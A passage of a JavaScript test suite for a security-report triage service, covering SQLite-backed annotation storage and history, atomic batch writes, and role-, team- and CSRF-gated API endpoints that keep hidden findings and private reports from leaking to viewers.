  assert.equal((await upload('/api/admin/teams/delete', aCk, csrf, JSON.stringify({ teamId }))).statusCode, 404) // gone
  await db.close()
})

test('db: finding triage — set/list by id, whole-entry upsert, null/empty tombstones, batch atomicity, login snapshot', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const uid = await db.upsertUser({ githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)

  // Two entries: flagged false (the explicit un-flag tombstone) must round-trip
  // as false, not collapse to null; a writer already gone (updated_by NULL)
  // keeps the durable login snapshot, like uploaded_by_login on reports. Rows
  // are keyed by finding id alone — listTriage reads the ids it is asked for.
  await db.setTriage('f1', { color: 'red', comment: 'look', flagged: false }, uid, 'alice', now)
  await db.setTriage('f2', { triage: 'fixed', fix: 'PR-9', flagged: true }, null, 'ghost', now + 1)
  assert.deepEqual(await db.listTriage(['f1', 'f2', 'never']), [
    { findingId: 'f1', color: 'red', triage: null, comment: 'look', fix: null, flagged: false, updatedByLogin: 'alice', updatedAt: now },
    { findingId: 'f2', color: null, triage: 'fixed', comment: null, fix: 'PR-9', flagged: true, updatedByLogin: 'ghost', updatedAt: now + 1 },
  ])
  assert.deepEqual(await db.listTriage(['f2']), [
    { findingId: 'f2', color: null, triage: 'fixed', comment: null, fix: 'PR-9', flagged: true, updatedByLogin: 'ghost', updatedAt: now + 1 },
  ])
  assert.deepEqual(await db.listTriage([]), [])

  // Upsert replaces the WHOLE entry (no field merge — absent fields null out),
  // and the live login wins over a stale write-time snapshot while the user exists.
  await db.setTriage('f1', { triage: 'invalid' }, uid, 'old-alice', now + 2)
  assert.deepEqual(await db.listTriage(['f1']), [
    { findingId: 'f1', color: null, triage: 'invalid', comment: null, fix: null, flagged: null, updatedByLogin: 'alice', updatedAt: now + 2 },
  ])

  // null (and an all-absent entry) writes the tombstone: the row stays, every
  // field null, the writer and time stamped — "cleared", not "never set".
  await db.setTriage('f1', null, uid, 'alice', now + 3)
  await db.setTriage('f2', {}, uid, 'alice', now + 3)
  assert.deepEqual(await db.listTriage(['f1', 'f2']), [
    { findingId: 'f1', color: null, triage: null, comment: null, fix: null, flagged: null, updatedByLogin: 'alice', updatedAt: now + 3 },
    { findingId: 'f2', color: null, triage: null, comment: null, fix: null, flagged: null, updatedByLogin: 'alice', updatedAt: now + 3 },
  ])

  // A batch lands whole or not at all: the second entry has no finding id
  // (NOT NULL) — and the first must not be left behind when it fails.
  await db.setTriageEntries([['f4', { color: 'red' }], ['f5', null]], uid, 'alice', now + 4)
  assert.deepEqual((await db.listTriage(['f4', 'f5', 'f6'])).map((r) => [r.findingId, r.color]), [['f4', 'red'], ['f5', null]])
  await assert.rejects(async () => { await db.setTriageEntries([['f6', { comment: 'c' }], [null, { comment: 'd' }]], uid, 'alice', now + 5) }, /NOT NULL/u)
  assert.deepEqual((await db.listTriage(['f6'])), [])
  await db.close()
})

test('db: finding triage trail — one event per change, none for a no-op write, batches grouped, newest first', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const alice = await db.upsertUser({ githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  const bob = await db.upsertUser({ githubUserId: 2, login: 'bob', name: null, avatarUrl: null }, now)

  await db.setTriage('f1', { color: 'red' }, alice, 'alice', now)
  // The same entry again is a no-op: no event, and the row keeps its writer + time.
  await db.setTriage('f1', { color: 'red' }, bob, 'bob', now + 1)
  assert.deepEqual((await db.listTriage(['f1'])).map((r) => [r.updatedByLogin, r.updatedAt]), [['alice', now]])
  await db.setTriage('f1', { color: 'red', triage: 'fixed', flagged: false }, bob, 'bob', now + 2)
  await db.setTriage('f1', null, alice, 'alice', now + 3)
  const trail = await db.listTriageHistory('f1', 10)
  assert.deepEqual(trail.map((e) => [e.actorLogin, e.at, e.color, e.triage, e.flagged]), [
    ['alice', now + 3, null, null, null],
    ['bob', now + 2, 'red', 'fixed', false],
    ['alice', now, 'red', null, null],
  ])
  assert.ok(trail[0].seq > trail[1].seq && trail[1].seq > trail[2].seq, 'seq orders the trail')
  assert.equal(new Set(trail.map((e) => e.batchId)).size, 3, 'single writes are their own batches')
  // A batch shares one batch id across its changed entries; an unchanged one
  // (f1 is already cleared) adds nothing.
  await db.setTriageEntries([['f2', { fix: 'PR-1' }], ['f3', { comment: 'c' }], ['f1', null]], bob, 'bob', now + 4)
  const [e2] = await db.listTriageHistory('f2', 10)
  const [e3] = await db.listTriageHistory('f3', 10)
  assert.equal(e2.batchId, e3.batchId)
  assert.equal((await db.listTriageHistory('f1', 10)).length, 3)
  assert.equal((await db.listTriageHistory('f1', 2)).length, 2, 'limit applies')
  assert.deepEqual(await db.listTriageHistory('never', 10), [])
  // Everything is kept by default: a writer changing a value past the read cap
  // loses nothing — the read cap only pages what one call returns.
  for (let i = 0; i < MAX_TRIAGE_HISTORY + 5; i++) await db.setTriage('f9', { comment: `v${i}` }, bob, 'bob', now + 10 + i)
  const all = await db.listTriageHistory('f9', MAX_TRIAGE_HISTORY + 50)
  assert.equal(all.length, MAX_TRIAGE_HISTORY + 5)
  assert.equal(all.at(-1).comment, 'v0')
  assert.equal((await db.listTriageHistory('f9', MAX_TRIAGE_HISTORY)).length, MAX_TRIAGE_HISTORY, 'the read cap pages')
  await db.close()

  // An operator-set retention limit keeps only the newest that many per
  // finding, oldest trimmed first, other findings untouched.
  const capped = openSqliteManagedDb(':memory:', { triageHistoryLimit: 3 })
  const cid = await capped.upsertUser({ githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  for (let i = 0; i < 5; i++) await capped.setTriage('g', { comment: `v${i}` }, cid, 'alice', now + i)
  await capped.setTriage('h', { comment: 'once' }, cid, 'alice', now)
  assert.deepEqual((await capped.listTriageHistory('g', 10)).map((e) => e.comment), ['v4', 'v3', 'v2'])
  assert.equal((await capped.listTriageHistory('h', 10)).length, 1)
  await capped.close()
})

test('db: triage history resolves profiles by actor id and preserves attribution after deletion', async t => {
  const dir = await mkdtemp(join(tmpdir(), 'managed-history-profile-'))
  t.after(() => rm(dir, { recursive: true, force: true }))
  const path = join(dir, 'managed.sqlite')
  const db = openSqliteManagedDb(path)
  t.after(() => db.close())
  const profile = { githubUserId: 1, login: 'alice', name: 'Alice', avatarUrl: null }
  const id = await db.upsertUser(profile, 1)
  await db.setTriage('f', { triage: 'fixed' }, id, 'alice', 2)
  await db.upsertUser({ ...profile, login: 'alice-renamed', name: 'Alice Updated' }, 3)
  const actor = async () => (await db.listTriageHistory('f', 10)).map(({ actorId, actorLogin, actorName }) => ({ actorId, actorLogin, actorName }))
  assert.deepEqual(await actor(), [{ actorId: id, actorLogin: 'alice-renamed', actorName: 'Alice Updated' }])
  const raw = new DatabaseSync(path)
  try { raw.prepare('DELETE FROM managed_user WHERE id = ?').run(id) } finally { raw.close() }
  // A reused login must never attach another person's name or avatar to an old event.
  await db.upsertUser({ ...profile, githubUserId: 2, name: 'Different Alice' }, 4)
  assert.deepEqual(await actor(), [{ actorId: null, actorLogin: 'alice', actorName: null }])
  await db.setTriage('legacy', { flagged: true }, null, null, 5)
  const [legacy] = await db.listTriageHistory('legacy', 10)
  assert.equal(legacy.actorId, null)
  assert.equal(legacy.actorLogin, null)
  assert.equal(legacy.actorName, null)
})

test('db: permanent triage deletion rolls back current rows if history deletion fails', async (t) => {
  const dir = await mkdtemp(join(tmpdir(), 'managed-triage-delete-'))
  t.after(() => rm(dir, { recursive: true, force: true }))
  const path = join(dir, 'managed.sqlite')
  const db = openSqliteManagedDb(path)
  t.after(() => db.close())
  await db.setTriage('deleted', { comment: 'Must be atomic' }, null, 'writer', 100)
  await db.setTriage('retained', { fix: 'Keep this' }, null, 'writer', 101)
  await db.setTriage('history-only', { comment: 'Legacy history' }, null, 'writer', 102)
  const raw = new DatabaseSync(path)
  t.after(() => raw.close())
  // Reproduce a legacy orphan and inject a failure in the second DELETE.
  raw.exec("DELETE FROM managed_finding_triage WHERE finding_id = 'history-only'")
  raw.exec(`CREATE TRIGGER fail_history_delete BEFORE DELETE ON managed_finding_triage_event
    BEGIN SELECT RAISE(ABORT, 'test history deletion failure'); END`)
  await assert.rejects(db.deleteTriage(['deleted']), /test history deletion failure/u)
  assert.equal((await db.listTriage(['deleted'])).length, 1, 'the first DELETE is rolled back')
  assert.equal((await db.listTriageHistory('deleted', 10)).length, 1)
  raw.exec('DROP TRIGGER fail_history_delete')
  assert.equal(await db.deleteTriage(['deleted', 'deleted', 'history-only']), 1, 'the count describes current annotations, not event rows')
  assert.deepEqual(await db.listTriageHistory('deleted', 10), [])
  assert.deepEqual(await db.listTriageHistory('history-only', 10), [])
  assert.equal((await db.listTriage(['retained'])).length, 1)
  assert.equal((await db.listTriageHistory('retained', 10)).length, 1)
  assert.equal(await db.deleteTriage([]), 0)
})

test('parseTriageEntryPatch: full/partial/null round-trip; malformed values are invalid', () => {
  // Full + partial patches pass through; empty strings count as absent.
  assert.deepEqual(parseTriageEntryPatch({ color: 'red', triage: 'fixed', comment: 'c', fix: 'PR-1', flagged: true }),
    { color: 'red', triage: 'fixed', comment: 'c', fix: 'PR-1', flagged: true })
  assert.deepEqual(parseTriageEntryPatch({ comment: 'only' }), { comment: 'only' })
  assert.deepEqual(parseTriageEntryPatch({ color: '', comment: '' }), {})
  // flagged:false is a real value (the explicit un-flag tombstone), not empty.
  assert.deepEqual(parseTriageEntryPatch({ flagged: false }), { flagged: false })
  // null = clear; unknown keys (e.g. the client-local ignoredReports) are ignored.
  assert.equal(parseTriageEntryPatch(null), null)
  assert.deepEqual(parseTriageEntryPatch({ fix: 'x', ignoredReports: ['r.json'] }), { fix: 'x' })
  // Malformed: unknown bucket, over-cap strings, non-boolean flag, non-objects.
  assert.equal(parseTriageEntryPatch({ triage: 'wizard' }), 'invalid')
  assert.equal(parseTriageEntryPatch({ comment: 'x'.repeat(10_001) }), 'invalid')
  assert.equal(parseTriageEntryPatch({ color: 'x'.repeat(51) }), 'invalid')
  assert.equal(parseTriageEntryPatch({ flagged: 'yes' }), 'invalid')
  assert.equal(parseTriageEntryPatch({ color: 42 }), 'invalid')
  assert.equal(parseTriageEntryPatch('red'), 'invalid')
  assert.equal(parseTriageEntryPatch([]), 'invalid')
})

// Shared fixture for the report-triage endpoint tests: admin alice (in no
// team); three Blue members on repo 7 — bob (role triage, sees security but
// not dependencies), carol (role view, sees dependencies but not security),
// dave (role none) — plus erin (role triage) in Green, whose repo 8 has no
// report. One stored report on repo 7 with an own / dependency / security
// finding, ids explicit so the triage keys are stable.
async function reportTriageFixture(db, reportStore) {
  const now = Date.now()
  const mk = (githubUserId, login, offset) => createSession(config, db, { githubUserId, login, name: null, avatarUrl: null }, now + offset)
  const adminSess = await mk(1, 'alice', 0)
  await db.setUserRole(adminSess.userId, 'admin')
  const bobSess = await mk(2, 'bob', 1000)
  const carolSess = await mk(3, 'carol', 2000)
  const daveSess = await mk(4, 'dave', 3000)
  const erinSess = await mk(5, 'erin', 4000)
  const frankSess = await mk(6, 'frank', 5000)
  const userOf = async (sess) => (await readSession(config, db, cookiePair(sess.setCookie), now)).user
  const admin = await userOf(adminSess)
  const bob = await userOf(bobSess)
  const carol = await userOf(carolSess)
  const dave = await userOf(daveSess)
  const erin = await userOf(erinSess)
  const frank = await userOf(frankSess)
  await db.setUserRole(bob.id, 'triage')
  await db.setUserRole(carol.id, 'view')
  await db.setUserRole(erin.id, 'triage') // dave stays 'none'
  await db.setUserRole(frank.id, 'manage') // frank is in no team
  await db.selectRepo({ repoId: 7, fullName: 'o/r', private: false, installationId: null, defaultBranch: 'main', htmlUrl: 'h', addedBy: admin.id }, now)
  await db.selectRepo({ repoId: 8, fullName: 'o/other', private: false, installationId: null, defaultBranch: 'main', htmlUrl: 'h', addedBy: admin.id }, now)
  const blue = randomUUID()
  await db.createTeam(blue, 'Blue', now)
  await db.setTeamRepo(blue, 7, null)
  await db.setTeamMember(blue, bob.id, { dependencies: false, security: true })
  await db.setTeamMember(blue, carol.id, { dependencies: true, security: false })
  await db.setTeamMember(blue, dave.id, { dependencies: true, security: true })
  const green = randomUUID()
  await db.createTeam(green, 'Green', now)
  await db.setTeamRepo(green, 8, null)
  await db.setTeamMember(green, erin.id, { dependencies: true, security: true })
  const reportId = randomUUID()
  await db.insertReport({ id: reportId, filename: 'scan.json', contentType: 'application/json', byteSize: 5, sha256: 'x', uploadedBy: admin.id, uploadedByLogin: 'alice', repoId: 7, bundleId: null, bundleIntegrity: null, visible: true }, now)
  await reportStore.put(reportId, Buffer.from(JSON.stringify({ source: 'native', findings: [
    { id: 'own', file: 'src/a.js' },
    { id: 'dep', file: 'node_modules/x/y.js' },
    { id: 'sec', file: 'src/b.js', security: true },
  ] })))
  return { now, reportId, admin, adminSess, bobSess, carolSess, daveSess, erinSess, frankSess }
}

for (const permission of ['dependencies', 'security']) {
  for (const operation of ['entries', 'history', 'write']) {
    test(`triage ${operation} rechecks ${permission} visibility after a cold report read`, async t => {
      const db = openSqliteManagedDb(':memory:')
      t.after(() => db.close())
      const store = fakeBlobStore()
      const fx = await reportTriageFixture(db, store)
      const userId = fx.bobSess.userId
      const team = (await db.listTeams()).find(item => item.name === 'Blue')
      await db.setTeamMember(team.id, userId, { dependencies: true, security: true })
      const hidden = permission === 'dependencies' ? 'dep' : 'sec'
      const keys = ['own', hidden].map(id => at(7, id))
      for (const id of ['own', hidden]) await db.setTriage(at(7, id), { fix: `before ${id}` }, fx.admin.id, 'alice', fx.now)
      const before = await db.listTriage(keys)
      const beforeHistory = await db.listTriageHistory(at(7, hidden), 20)
      const gate = Promise.withResolvers(), started = Promise.withResolvers()
      const get = store.get
      let reads = 0
      store.get = async id => {
        if (reads++ === 0) { started.resolve(); await gate.promise }
        return get(id)
      }
      const { send, upload } = bundleHarness(db, config, store)
      const cookie = cookiePair(fx.bobSess.setCookie), path = `/api/reports/${fx.reportId}/triage`
      const response = operation === 'write'
        ? upload(path, cookie, fx.bobSess.csrfToken, JSON.stringify({ entries: { own: { fix: 'must not partially write' }, [hidden]: { fix: 'revoked' } } }))
        : send('GET', operation === 'history' ? `${path}/history?finding=${hidden}` : path, cookie)
      await started.promise
      await db.setTeamMember(team.id, userId, { dependencies: true, security: true, [permission]: false })
      gate.resolve()
      const res = await response
      assert.equal(res.statusCode, 404)
      assert.deepEqual(JSON.parse(res.body), { error: 'workspace-changed' })
      assert.deepEqual(await db.listTriage(keys), before)
      assert.deepEqual(await db.listTriageHistory(at(7, hidden), 20), beforeHistory)
      // The still-visible finding remains usable, including through the cache.
      assert.equal((await upload(path, cookie, fx.bobSess.csrfToken, JSON.stringify({ entries: { own: { fix: 'allowed' } } }))).statusCode, 200)
    })
  }
}

test('workspace history enforces roles and current report access before search, totals, and pagination', async (t) => {
  const db = openSqliteManagedDb(':memory:')
  t.after(() => db.close())
  const reportStore = fakeBlobStore()
  const fx = await reportTriageFixture(db, reportStore)
  const { send, upload } = bundleHarness(db, config, reportStore)
  const path = '/api/admin/history'
  const adminCookie = cookiePair(fx.adminSess.setCookie)
  const managerCookie = cookiePair(fx.frankSess.setCookie)
  assert.equal((await send('GET', path)).statusCode, 401)
  for (const session of [fx.bobSess, fx.carolSess, fx.daveSess]) {
    assert.equal((await send('GET', path, cookiePair(session.setCookie))).statusCode, 403)
  }
  assert.equal((await send('POST', path, adminCookie)).statusCode, 405)
  for (const query of ['page=0', 'page=Infinity', 'limit=0', 'limit=101', 'limit=1.5', 'kind=unknown', `q=${'a'.repeat(501)}`, `repo=${'r'.repeat(501)}`, `actor=${'a'.repeat(501)}`]) {
    assert.equal((await send('GET', `${path}?${query}`, adminCookie)).statusCode, 400)
  }
  // Where the team's report sits, the root of repository 7: a finding it carries, and one it does not.
  await db.setTriage(at(7, 'own'), { color: 'red' }, fx.admin.id, 'alice', fx.now)
  await db.setTriage(at(7, 'foreign'), { color: 'blue' }, fx.daveSess.userId, 'private-user', fx.now + 1)
  const read = async (cookie, query = '') => {
    const res = await send('GET', path + query, cookie)
    assert.equal(res.statusCode, 200)
    assert.equal(res.headers['cache-control'], 'no-store')
    return JSON.parse(res.body)
  }
  assert.equal((await read(managerCookie)).total, 0, 'a manager outside any team sees no activity')
  assert.deepEqual((await read(managerCookie)).filters, { repos: [], users: [] })
  const team = (await db.listTeams()).find(row => row.name === 'Blue')
  await db.setTeamMember(team.id, fx.frankSess.userId, { dependencies: false, security: false })

  // A private report in another repository carries a finding of the same ID. A
  // change there is that repository's own, and the manager is told nothing of it.
  // One kept where the team's report sits that names the private report (as one
  // whose report has since moved away does) is told under the report the manager
  // can read. The private report's name and repository must not leak through the
  // events, their search fields, or totals.
  await db.insertReport({ id: 'private-report', filename: 'confidential.json', contentType: 'application/json', byteSize: 2, sha256: 'secret', uploadedBy: fx.admin.id, repoId: 8, visible: false, bundleId: null, bundleIntegrity: null }, fx.now)
  await db.setTriageEntries([[at(8, 'own'), { triage: 'invalid' }]], fx.admin.id, 'alice', fx.now + 2, 'private-report')
  await db.setTriageEntries([[at(7, 'own'), { triage: 'fixed' }]], fx.admin.id, 'alice', fx.now + 2, 'private-report')
  const manager = await read(managerCookie, '?limit=1')
  assert.equal(manager.total, 3)
  assert.equal(manager.history.length, 1)
  assert.equal(manager.history[0].reportId, fx.reportId)
  assert.equal(manager.history[0].repo, 'o/r')
  assert.doesNotMatch(JSON.stringify(manager), /confidential|private-report|o\/other/u)
  assert.equal((await read(managerCookie, '?q=confidential')).total, 0)
  assert.equal((await read(managerCookie, '?repo=o%2Fother')).total, 0)
  assert.equal((await read(managerCookie, '?actor=user:unknown')).total, 0)
  assert.equal((await read(managerCookie, `?actor=user:${fx.daveSess.userId}`)).total, 0)
  assert.equal(manager.filters.users.some(user => user.id === `user:${fx.daveSess.userId}`), false)
  assert.equal((await read(managerCookie, `?repo=o%2Fr&actor=user:${fx.admin.id}&kind=triage&limit=1&page=2`)).total, 2)
  assert.equal((await read(adminCookie, `?repo=o%2Fother&actor=user:${fx.admin.id}&kind=triage`)).total, 2)
  assert.deepEqual(manager.filters, { repos: ['o/r'], users: [{ id: `user:${fx.admin.id}`, userId: fx.admin.id, login: 'alice', name: null, detail: null }] })
  assert.equal((await read(managerCookie, '?kind=upload')).total, 1)
  assert.equal((await read(adminCookie, '?q=confidential&kind=triage')).total, 2)

  const write = await upload(`/api/reports/${fx.reportId}/triage`, adminCookie, fx.adminSess.csrfToken, JSON.stringify({ entries: { dep: { fix: 'private annotation body' } } }))
  assert.equal(write.statusCode, 200)
  const events = await read(adminCookie, '?kind=triage&q=dep')
  assert.equal(events.history[0].reportId, fx.reportId)
  assert.equal(events.history[0].report, 'scan.json')
  assert.doesNotMatch(JSON.stringify(events), /private annotation body/u)
  await db.setReportVisible(fx.reportId, false)
  assert.equal((await read(managerCookie)).total, 4, 'managers can oversee unpublished reports within their team scopes')
  await db.setReportVisible(fx.reportId, true)
  await db.removeTeamRepo(team.id, 7)
  await db.setTeamRepo(team.id, 7, 'allowed')
  assert.equal((await read(managerCookie)).total, 0, 'team repository paths are enforced')
  // The report is the manager's again where it sits now. What was written where
  // it sat before stays there; what is written here is told.
  await db.setReportRepo(fx.reportId, 7, 'allowed/subdir')
  assert.equal((await read(managerCookie)).total, 1)
  assert.equal((await read(managerCookie, '?kind=triage')).total, 0)
  assert.equal((await upload(`/api/reports/${fx.reportId}/triage`, adminCookie, fx.adminSess.csrfToken, JSON.stringify({ entries: { own: { color: 'blue' } } }))).statusCode, 200)
  assert.equal((await read(managerCookie)).total, 2)
  await db.removeTeamMember(team.id, fx.frankSess.userId)
  assert.equal((await read(managerCookie)).total, 0, 'membership revocation applies without restarting')
})

test('workspace history records successful content and access changes, but not failed or duplicate mutations', async (t) => {
  const db = openSqliteManagedDb(':memory:')
  t.after(() => db.close())
  const reportStore = fakeBlobStore()
  const fx = await reportTriageFixture(db, reportStore)
  const { send, upload } = bundleHarness(db, config, reportStore)
  const cookie = cookiePair(fx.adminSess.setCookie)
  const csrf = fx.adminSess.csrfToken
  const post = (path, body, token = csrf) => upload(`/api/admin/${path}`, cookie, token, JSON.stringify(body))
  const history = async () => JSON.parse((await send('GET', '/api/admin/history', cookie)).body).history
  const count = async () => (await history()).length
  const baseline = await count()
  const wholeRepoTeam = (await db.listTeams()).find(team => team.name === 'Blue')
  assert.equal((await post('teams/set-repo', { teamId: wholeRepoTeam.id, repoId: 7, path: 'src' })).statusCode, 200)
  assert.equal(await count(), baseline, 'a whole-repository grant already covers every subpath')
  assert.equal((await post('reports/set-visible', { reportId: fx.reportId, visible: false }, null)).statusCode, 403)
  assert.equal((await post('reports/set-visible', { reportId: 'missing', visible: true })).statusCode, 404)
  assert.equal(await count(), baseline)
  await post('reports/set-visible', { reportId: fx.reportId, visible: false })
  await post('reports/set-visible', { reportId: fx.reportId, visible: false })
  assert.equal(await count(), baseline + 1)
  await post('reports/set-repo', { reportId: fx.reportId, repoId: 8, directory: 'src' })
  await post('set-role', { userId: fx.bobSess.userId, role: 'manage' })
  await post('set-role', { userId: fx.bobSess.userId, role: 'manage' })
  const team = JSON.parse((await post('teams', { name: 'New team' })).body)
  await post('teams', { name: 'New team' }) // conflict
  await post('teams/rename', { teamId: team.id, name: 'Renamed team' })
  await post('teams/rename', { teamId: team.id, name: 'Renamed team' })
  await post('teams/set-member', { teamId: team.id, userId: fx.bobSess.userId, security: true })
  await post('teams/set-member', { teamId: team.id, userId: fx.bobSess.userId, security: true })
  await post('teams/set-repo', { teamId: team.id, repoId: 7, path: 'src' })
  await post('teams/set-repo', { teamId: team.id, repoId: 7, path: 'src' })
  await post('teams/remove-repo', { teamId: team.id, repoId: 7, path: 'src' })
  await post('teams/remove-member', { teamId: team.id, userId: fx.bobSess.userId })
  await post('teams/delete', { teamId: team.id })
  await post('repositories/select', { repoId: 7, selected: false })
  await post('repositories/select', { repoId: 7, selected: false })
  const entries = await history()
  assert.equal(entries.length, baseline + 11, 'repeated edits and rejected changes add no entries')
  assert.ok(entries.some(entry => entry.kind === 'visibility' && entry.report === 'scan.json'))
  assert.ok(entries.some(entry => entry.action.includes("bob's role to manage")))
  assert.ok(entries.some(entry => entry.action.includes('deleted team Renamed team')))
  assert.ok(entries.every(entry => entry.actor === 'alice'))

  await post('reports/set-repo', { reportId: fx.reportId, repoId: null })
  const detachedCount = await count()
  await post('reports/set-repo', { reportId: fx.reportId, repoId: null, directory: 'ignored/when/detached' })
  assert.equal(await count(), detachedCount, 'detached reports always store an empty directory')

  const bundle = JSON.parse((await upload('/api/admin/bundles', cookie, csrf, Buffer.from('archive'), { 'x-bundle-filename': 'archive.zip' })).body)
  const afterUpload = await count()
  await upload('/api/admin/bundles', cookie, csrf, Buffer.from('archive'))
  assert.equal(await count(), afterUpload, 'deduplicated uploads produce one event')
  await post('bundles/set-repo', { bundleId: bundle.id, repoId: 8 })
  assert.equal((await send('DELETE', `/api/admin/bundles/${bundle.id}`, cookie, csrf)).statusCode, 200)
  assert.equal((await send('DELETE', `/api/admin/reports/${fx.reportId}`, cookie, csrf)).statusCode, 200)
  const deleted = await history()
  assert.ok(deleted.some(entry => entry.kind === 'delete' && entry.report === 'scan.json'))
  assert.equal(deleted.filter(entry => entry.kind === 'upload').length, 2, 'uploads survive deletion')
})

test('filterReportContent: a groups-shaped dump is filtered the same way, under its own key', () => {
  const grouped = JSON.stringify({ source: 'native', groups: [
    [{ id: 'a', file: 'src/a.js' }],
    [{ id: 'd', file: 'node_modules/x/y.js' }],
    [{ id: 's', file: 'src/s.js', security: true }, { id: 's2', file: 'src/s2.js' }],
  ] })
  const ids = (s) => JSON.parse(s).groups.map((g) => g[0].id)
  const noDeps = filterReportContent(grouped, { dependencies: false, security: true })
  assert.deepEqual(ids(noDeps), ['a', 's'])
  assert.equal(JSON.parse(noDeps).findings, undefined, 'written back as groups, no findings key invented')
  assert.deepEqual(ids(filterReportContent(grouped, { dependencies: true, security: false })), ['a', 'd'])
  assert.deepEqual(ids(filterReportContent(grouped, { dependencies: false, security: false })), ['a'])
  assert.equal(filterReportContent(grouped, { dependencies: true, security: true }), grouped)
})

test('GET /api/reports/<id>/triage: view-gated (401/404), entries filtered to the viewer visible findings', async () => {
  const db = openSqliteManagedDb(':memory:')
  const reportStore = fakeBlobStore()
  const fx = await reportTriageFixture(db, reportStore)
  const { send } = bundleHarness(db, config, reportStore)
  // Seed one entry per finding straight through the db, where the report sits
  // (the root of repository 7) — the endpoint's READ side (gating + per-viewer
  // filtering) is what's under test here.
  await db.setTriage(at(7, 'own'), { color: 'red' }, fx.admin.id, 'alice', fx.now)
  await db.setTriage(at(7, 'dep'), { triage: 'invalid' }, fx.admin.id, 'alice', fx.now)
  await db.setTriage(at(7, 'sec'), { fix: 'urgent', flagged: false }, fx.admin.id, 'alice', fx.now)
  // An entry on a finding no report carries, and one the report carries but
  // nobody annotated: neither shows up.
  await db.setTriage(at(7, 'elsewhere'), { color: 'blue' }, fx.admin.id, 'alice', fx.now)

  const T = (id) => `/api/reports/${id}/triage`
  assert.equal((await send('GET', T(fx.reportId), null)).statusCode, 401) // unauthenticated
  assert.equal((await send('GET', T(fx.reportId), cookiePair(fx.daveSess.setCookie))).statusCode, 403) // role 'none', even in-team
  assert.equal((await send('GET', T(fx.reportId), cookiePair(fx.erinSess.setCookie))).statusCode, 404) // wrong team (no repo 7)
  assert.equal((await send('GET', T(fx.reportId), cookiePair(fx.frankSess.setCookie))).statusCode, 404) // manage, but no membership (the admin surface is his read path)
  assert.equal((await send('GET', T(randomUUID()), cookiePair(fx.adminSess.setCookie))).statusCode, 404) // unknown report
  assert.equal((await send('PUT', T(fx.reportId), cookiePair(fx.adminSess.setCookie))).statusCode, 405) // GET/POST only

  // admin (in no team) sees every entry, unfiltered; flagged:false round-trips.
  const adminRes = await send('GET', T(fx.reportId), cookiePair(fx.adminSess.setCookie))
  assert.equal(adminRes.statusCode, 200)
  assert.deepEqual(JSON.parse(adminRes.body), { entries: {
    own: { color: 'red' },
    dep: { triage: 'invalid' },
    sec: { fix: 'urgent', flagged: false },
  } })
  // bob (security yes, dependencies no) has the 'dep' entry withheld — an
  // entry on a stripped finding would leak that the finding exists.
  const bobRes = await send('GET', T(fx.reportId), cookiePair(fx.bobSess.setCookie))
  assert.equal(bobRes.statusCode, 200)
  assert.deepEqual(Object.keys(JSON.parse(bobRes.body).entries).toSorted(), ['own', 'sec'])
  // carol (dependencies yes, security no) has 'sec' withheld instead.
  const carolRes = await send('GET', T(fx.reportId), cookiePair(fx.carolSess.setCookie))
  assert.deepEqual(Object.keys(JSON.parse(carolRes.body).entries).toSorted(), ['dep', 'own'])

  // Entries are per finding id, shared by every report carrying the finding
  // in the same place: a re-scan (same repo, 'own' again plus a new finding) reads 'own' as is,
  // and a cleared entry arrives as null — the tombstone, unlike 'new', which
  // the server has never seen.
  const rescanId = randomUUID()
  await db.insertReport({ id: rescanId, filename: 'scan2.json', contentType: 'application/json', byteSize: 5, sha256: 'y', uploadedBy: fx.admin.id, uploadedByLogin: 'alice', repoId: 7, bundleId: null, bundleIntegrity: null, visible: true }, fx.now)
  await reportStore.put(rescanId, Buffer.from(JSON.stringify({ source: 'native', findings: [{ id: 'own', file: 'src/a.js' }, { id: 'new', file: 'src/c.js' }] })))
  await db.setTriage(at(7, 'sec'), null, fx.admin.id, 'alice', fx.now + 1)
  assert.deepEqual(JSON.parse((await send('GET', T(rescanId), cookiePair(fx.bobSess.setCookie))).body), { entries: { own: { color: 'red' } } })
  assert.deepEqual(JSON.parse((await send('GET', T(fx.reportId), cookiePair(fx.bobSess.setCookie))).body), { entries: { own: { color: 'red' }, sec: null } })

  // A pre-deduplicated (groups-shaped) dump is filtered for the viewer just the
  // same: bob (no dependencies) must not learn of 'dep' through its entry.
  const groupedId = randomUUID()
  await db.insertReport({ id: groupedId, filename: 'scan3.json', contentType: 'application/json', byteSize: 5, sha256: 'z', uploadedBy: fx.admin.id, uploadedByLogin: 'alice', repoId: 7, bundleId: null, bundleIntegrity: null, visible: true }, fx.now)
  await reportStore.put(groupedId, Buffer.from(JSON.stringify({ source: 'native', groups: [
    [{ id: 'own', file: 'src/a.js' }, { id: 'own2', file: 'src/a2.js' }],
    [{ id: 'dep', file: 'node_modules/x/y.js' }],
  ] })))
  assert.deepEqual(JSON.parse((await send('GET', T(groupedId), cookiePair(fx.bobSess.setCookie))).body), { entries: { own: { color: 'red' } } })
  assert.deepEqual(JSON.parse((await send('GET', T(groupedId), cookiePair(fx.adminSess.setCookie))).body), { entries: { own: { color: 'red' }, dep: { triage: 'invalid' } } })
  await db.close()
})

test('POST /api/reports/<id>/triage: CSRF + role/membership gating, validation, visibility, clear + overwrite', async () => {
  const db = openSqliteManagedDb(':memory:')
  const reportStore = fakeBlobStore()
  const fx = await reportTriageFixture(db, reportStore)
  const { upload, send } = bundleHarness(db, config, reportStore)
  const T = `/api/reports/${fx.reportId}/triage`
  const bCk = cookiePair(fx.bobSess.setCookie)
  const post = (cookie, csrf, payload) => upload(T, cookie, csrf, JSON.stringify(payload))

  // Gating: CSRF missing → 403; role below 'triage' (carol view / dave none)
  // and a triage-role NON-member (erin) → 404 — existence and denial both hidden.
  assert.equal((await post(bCk, null, { entries: { own: null } })).statusCode, 403)
  assert.equal((await post(cookiePair(fx.carolSess.setCookie), fx.carolSess.csrfToken, { entries: { own: null } })).statusCode, 404)
  assert.equal((await post(cookiePair(fx.daveSess.setCookie), fx.daveSess.csrfToken, { entries: { own: null } })).statusCode, 403)
  assert.equal((await post(cookiePair(fx.erinSess.setCookie), fx.erinSess.csrfToken, { entries: { own: null } })).statusCode, 404)
  // ...and so does a manage-role NON-member: nobody writes triage on a report
  // they can't read through this plane (write ⊆ read).
